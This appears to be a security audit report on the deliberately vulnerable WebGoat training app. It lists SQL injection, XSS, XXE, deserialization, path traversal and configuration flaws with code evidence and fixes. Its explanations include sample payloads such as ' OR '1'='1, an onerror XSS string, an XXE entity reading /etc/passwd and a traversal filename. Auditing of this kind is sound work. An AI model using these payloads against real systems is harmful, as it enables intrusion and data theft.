- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement executed via `statement.executeQuery()`. An attacker can bypass authentication by submitting `auth_tan` such as `' OR '1'='1` (with any `name`), causing the `AND auth_tan = '...'` clause to always evaluate true. This returns all employee records, defeating the authentication check and exfiltrating confidential data (salaries, TANs, personal data). Since the query uses `SELECT *` and the result set is rendered back to the user, this is a direct confidentiality breach. The statement should use a `PreparedStatement` with bound parameters.

### [HIGH] SQL Injection in access log write (second query)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The `action` argument is the attacker-controlled, unsanitized query string built from `name`/`auth_tan` (only single quotes are replaced with double quotes at line 132, which does not neutralize injection — `'"'` still terminates/alters the SQL string context differently, and the replacement itself is applied to the raw user input before interpolation). An attacker can craft input that breaks out of the `VALUES` string and append arbitrary statements via stacked-query techniques (e.g., `; UPDATE employees SET salary=... --`), enabling modification or destruction of data through a supposedly read-only endpoint. Use a `PreparedStatement` here as well.

### [MEDIUM] Reflected/Stored XSS via unescaped query results and error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118` (also lines 89, 95)
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
```java
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Database values returned by the query are concatenated into an HTML table without any output encoding, and the result is returned as the endpoint's response body. Because the SQL injection above lets an attacker control both the rows returned and (via the log insert or other lesson tables) data stored in the database, an attacker can inject `<script>` payloads that are then rendered in another user's browser (stored XSS), enabling session hijacking or actions on behalf of the victim. Additionally, `e.getMessage()` from `SQLException` often echoes the offending user input back unescaped, providing a reflected XSS vector. All dynamic content should be HTML-escaped before being placed in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` (bound via `@RequestParam` on `POST /SqlInjection/attack9`) are concatenated directly into a SQL statement that is executed with `statement.execute(queryInjection)` on line 65, with no parameterization or input sanitization. An attacker can break out of the string literals and append arbitrary SQL, e.g. `name = ' OR '1'='1' --` to bypass the authentication predicate, or use stacked/UPDATE payloads (the connection is updatable, `CONCUR_UPDATABLE`, and auto-commit is disabled so the attacker-controlled statement runs in a transaction that is committed on line 72 when the success condition is met). This allows unauthorized reading and modification of the `employees` table (e.g., changing salary values), i.e., a broken-access-control/integrity violation. The fix is to use a `PreparedStatement` with bound parameters (`?`) instead of string concatenation.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure Deserialization of Untrusted XML via XStream (CVE-2013-7285 pattern)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is attacker-controlled and is passed directly to `XStream.fromXML()` without enabling XStream's security framework (`XStream.addPermission()` / `allowTypes()`), without a `Converter`, and with no type deny-listing. The only "sanitization" is removing `+`, `\r`, `\n`, and whitespace around angle brackets, which does not prevent deserialization attacks at all. Because no type permissions are configured, XStream will instantiate arbitrary classes named in the XML, which is the classic remote code execution pattern from CVE-2013-7285: an attacker submits a payload such as a crafted `dynamic-proxy`/`EventHandler` or `ProcessBuilder`-based XML element, causing arbitrary code execution on the server when `fromXML()` (or the subsequent `contact.getFirstName()` trigger) invokes methods on the deserialized object. Impact is full remote code execution with the privileges of the application server. Remediation: never deserialize untrusted input with XStream without locking it down via `XStream.setupDefaultSecurity()` / explicit `allowTypes` whitelisting, or use a safe data format (e.g., JSON with a schema-validated binder).

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized user input concatenated into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The attacker-controlled request parameter `field1` (bound at line 49 via `@RequestParam String field1`) is concatenated directly into an HTML string without any output encoding or sanitization, and the resulting string is returned to the client in the response body through `.output(cart.toString())` on both the success (lines 79, 84) and failure (line 89) paths. An attacker can craft a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<img src=x onerror=alert(document.cookie)>&field2=x` and get arbitrary script/markup executed in the victim's browser when the response is rendered, enabling session hijacking, credential theft, or actions performed in the victim's authenticated session.

Additionally, the only defensive control present is a blocklist-style regex (`XSS_PATTERN`, lines 31–34) that merely checks whether the input matches a very specific `<script>alert(...)</script>` shape; it is trivially bypassed (e.g., event handlers, `<svg onload=...>`, missing semicolon, alternate casing/whitespace) and is used only to steer the lesson logic, not to sanitize output. No HTML encoding (e.g., OWASP Java Encoder, `HtmlUtils.htmlEscape`) is applied anywhere before reflection.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-supplied XML document in the request body (`@RequestBody String commentStr`) and parses it with external entity processing enabled (the `false` flag passed to `parseXml` disables the secure/hardened parser configuration, allowing DTDs and external entities). An attacker can submit a crafted XML document containing an external entity (e.g., an `ENTITY` pointing to a remote DTD hosted on an attacker-controlled server such as WebWolf) to perform blind/out-of-band XXE. This enables reading arbitrary files from the server (exfiltrated out-of-band to the attacker's listener), SSRF-style requests to internal services, and potentially SMB/NFS credential harvesting. The parsed entity content is reflected through `comment.getText()` or via the out-of-band channel, making exploitation fully practical.

### [LOW] Reflected exception details in failed attack result
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:85`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return failed(this).output(e.toString()).build();
}
```
- **Explanation**: The raw exception message (`e.toString()`) is returned to the client in the JSON response. Since the exception arises from parsing attacker-controlled XML, the error output can disclose internal implementation details such as file system paths (e.g., from `IOException`/`FileNotFoundException` when an attacker references local files via entities), library class names, and stack-derived messages. This information facilitates further attacks such as path traversal or targeted XXE payloads.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection due to conditionally disabled parser hardening
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser is only hardened when the caller passes `securityEnabled == true`; the code comment ("TODO fix me disabled for now") confirms the safe configuration is not applied by default. When `securityEnabled` is `false`, the `XMLInputFactory` retains its default settings, which permit resolution of external DTDs and external entities. An attacker who controls the `xml` string (e.g., by posting a crafted comment) can supply a DOCTYPE with an external entity such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` and have the file contents returned in the parsed comment, or reference `http://` URLs to perform SSRF / blind out-of-band data exfiltration. On Java versions that support it, crafted entity definitions can also be leveraged for denial of service (billion laughs). The correct fix is to unconditionally set `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to empty strings (and ideally disable DTD support entirely via `SUPPORT_DTD=false`), regardless of any flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-supplied XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
    if (checkSolution(comment)) {
```
- **Explanation**: The endpoint parses a fully attacker-controlled request body as XML whenever the `Content-Type` header contains `application/xml`. The `false` flag passed to `parseXml` leaves the parser in its permissive configuration (DOCTYPE declarations / external entities are not disabled on this code path), so an attacker can submit a document containing an external entity, e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`. The parsed entity content ends up in `comment.getText()`, which is stored via `comments.addComment(...)` and rendered back in the comments list, giving an out-of-band/read-back channel for arbitrary local file disclosure and internal SSRF (`http://` entities against internal services). The `checkSolution` logic (verifying the comment text contains filesystem directory names) confirms the parser resolves external entities on this path.

### [LOW] Exception stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:65-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML is caught and its full stack trace is placed into the response output. This leaks internal implementation details (class names, library versions, file system paths) and, combined with the XXE above, acts as an error-based exfiltration channel: an attacker can reference a non-existent resource such as `file:///etc/passwd` and read the target file's contents from the parser error message echoed back in the response.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts arbitrary user-supplied XML (`@RequestBody String commentStr`) and passes it to the XML parser with the "secure" flag explicitly set to `false`, meaning external entities and external DTDs are not disabled. An attacker can POST a crafted XML document containing an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to `/xxe/simple`. The parsed content is reflected back via the comment text (checked in `checkSolution` against directory names, confirming file-read works), enabling arbitrary local file disclosure, and via out-of-band techniques (the `/xxe/sampledtd` helper demonstrates the intended OOB exfiltration channel) to blind SSRF/file exfiltration. Depending on parser configuration, this can also be leveraged for SSRF against internal services and denial-of-service via entity expansion (billion laughs).

### [LOW] Reflected Exception Stack Trace to Client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing the user-controlled XML is caught and its full stack trace is returned in the HTTP response body. Stack traces can disclose internal class names, library versions, file system paths, and potentially embedded configuration values, aiding an attacker in fingerprinting the application and crafting further attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The client-supplied `multipartFile.getOriginalFilename()` is used unvalidated as the destination file name. `Path.resolve()` does not confine the result to the base directory: a filename such as `../../../../etc/cron.d/evil` (or an absolute path like `/tmp/evil.sh`, which `resolve()` accepts as-is) escapes the per-user upload directory. An authenticated attacker can therefore overwrite or create arbitrary files with the privileges of the WebWolf process anywhere on the file system, e.g. overwriting application configuration, cron jobs, or SSH keys — typically leading to remote code execution. The filename must be sanitized (e.g. `Paths.get(filename).getFileName()`) and the resolved path verified to still start with `destinationDir`.

### [LOW] Disclosure of server-side file system path
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: This endpoint returns the raw server-side directory path configured in `webwolf.fileserver.location` to any caller that can reach the endpoint. This leaks internal file system structure and installation details, which directly aids exploitation of the path traversal above (the attacker learns the exact base directory to traverse from) and other attacks requiring knowledge of the deployment layout.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder — passwords stored/compared in plaintext
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are compared as raw strings. Any database leak, backup, or SQL injection in the user store exposes every user's password directly, and the same plaintext credentials may be reused by victims on other systems. Spring Security explicitly marks this class as deprecated and unsafe for production. A proper adaptive hasher (BCrypt, Argon2, PBKDF2 via `DelegatingPasswordEncoder`) should be used instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application, including state-changing authenticated endpoints such as password reset flows (`/PasswordReset/**`) and user session actions. An attacker can craft a page that triggers authenticated requests against `webwolf` using the victim's session cookie (which is not marked `SameSite=Strict` here — the logout handler only deletes the `WEBWOLFSESSION` cookie, it does not set it). Combined with the session cookie, the attacker can perform actions as the logged-in victim (e.g., changing data, triggering password-reset flows) without their knowledge. If CSRF is disabled, every state-changing endpoint must instead enforce an alternate anti-CSRF mechanism (e.g., `SameSite=Lax/Strict` cookies plus origin checks), which is not present in this configuration.

### [MEDIUM] Unauthenticated access to file upload and file retrieval endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Both uploading files (`POST /files`) and reading uploaded files (`GET /files/**`, `GET /fileupload/**`) are permitted without any authentication. Any internet-reachable attacker can upload arbitrary content to the server and enumerate/retrieve files uploaded by other users (including files a victim was tricked into uploading via the `/landing` endpoint). This turns the deployment into an open file host: attackers can store malware/phishing payloads, read other users' uploaded data, and exhaust disk space (denial of service). Unless these endpoints are intentionally designed as an unauthenticated drop box, they require authentication and per-user authorization.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Spring Boot Actuator `env` endpoint exposed with full details
- **File**: `src/main/resources/application-webgoat.properties`:81-82
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` actuator endpoint is exposed over the web. The `env` endpoint returns the full Spring `Environment`, which includes every property in this file and every environment variable — e.g. `WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`, database connection strings, and any credentials injected via the environment. `configprops` likewise renders bound property values including secrets (Spring Boot masks only a narrow, pattern-based set of keys, and older versions mask even less). Combined with `show-details=always` on health, an attacker who can reach the application port (which in Docker deployments binds to `0.0.0.0` per the comment on line 46) can harvest credentials and configuration in a single unauthenticated request, leading to full compromise of the application and any secrets it holds.

### [MEDIUM] Hardcoded default keystore password for bundled private key
- **File**: `src/main/resources/application-webgoat.properties`:13-14
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore is shipped inside the application artifact (`classpath:goatkeystore.pkcs12`) and its password defaults to the hard-coded value `password`. Anyone who obtains the jar (it is a published, downloadable application) can extract the private key trivially. If a deployment does not override `WEBGOAT_KEYSTORE`, the server's TLS private key is publicly known, enabling man-in-the-middle attacks and full impersonation of the HTTPS endpoint even when SSL is enabled.

### [MEDIUM] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties`:1
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Configuring stack traces to always be returned in HTTP error bodies leaks internal implementation details to any user who can trigger an error (malformed input, unhandled exceptions, etc.). Stack traces disclose package structures, library versions, file system paths, SQL/Hibernate fragments, and sometimes secret values that happened to be in scope. This information directly aids exploitation of other vulnerabilities and has no defensive value in a deployed application.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties`:16
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is disabled by default, so all traffic — including session cookies and user credentials on login — is transmitted in cleartext unless the operator explicitly sets `WEBGOAT_SSLENABLED=true`. Any network attacker positioned between the client and the server (which, per line 46, may bind to `0.0.0.0` in Docker) can intercept session tokens and credentials via passive sniffing or active MITM.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The login password is hardcoded in client-side JavaScript, which is delivered to every browser. Any user can view the page source (or the bundled JS file) and retrieve the plaintext credential for user `Jerry`, allowing them to authenticate directly to the `JWT/refresh/login` endpoint as that user, bypassing any intended access control. Credentials must never be embedded in client-side code; authentication should be handled server-side (e.g., via a login form posting user-supplied credentials over TLS).

### [MEDIUM] JWT access and refresh tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the page's origin. Any XSS vulnerability (or a compromised third-party script) allows an attacker to exfiltrate both tokens and replay them to impersonate the user, including obtaining new access tokens via the refresh endpoint until the refresh token expires or is revoked. Tokens should be kept in memory or in `HttpOnly`/`Secure`/`SameSite` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via injection of server-controlled feedback/output into `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173` (also `:180` and `:157`)
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    ...
},
...
if (data.status == 403) {
    this.renderFeedback(data.responseText);
}
```
- **Explanation**: The `feedback` and `output` fields of the AJAX response (and, on a 403, the raw `responseText` of the error response) are inserted directly into the DOM with jQuery's `.html()`, which parses and executes embedded HTML/JavaScript. These values are derived from user-supplied input echoed back by the lesson endpoints (e.g., a value typed into an attack form and reflected in the output), so an attacker can inject a payload such as `<img src=x onerror=alert(document.cookie)>` into a form field and have arbitrary JavaScript execute in the context of the WebGoat application when the response is rendered. The `removeSlashesFromJSON()` helper actively strips backslash escape sequences (`\\(` → `$1`), further weakening any server-side escaping of quotes/special characters before the content reaches the `.html()` sink. Executed script runs with the victim's session and can steal cookies/tokens or perform actions on their behalf. The correct fix is to insert this content with `.text()` (or sanitize it) instead of `.html()`.
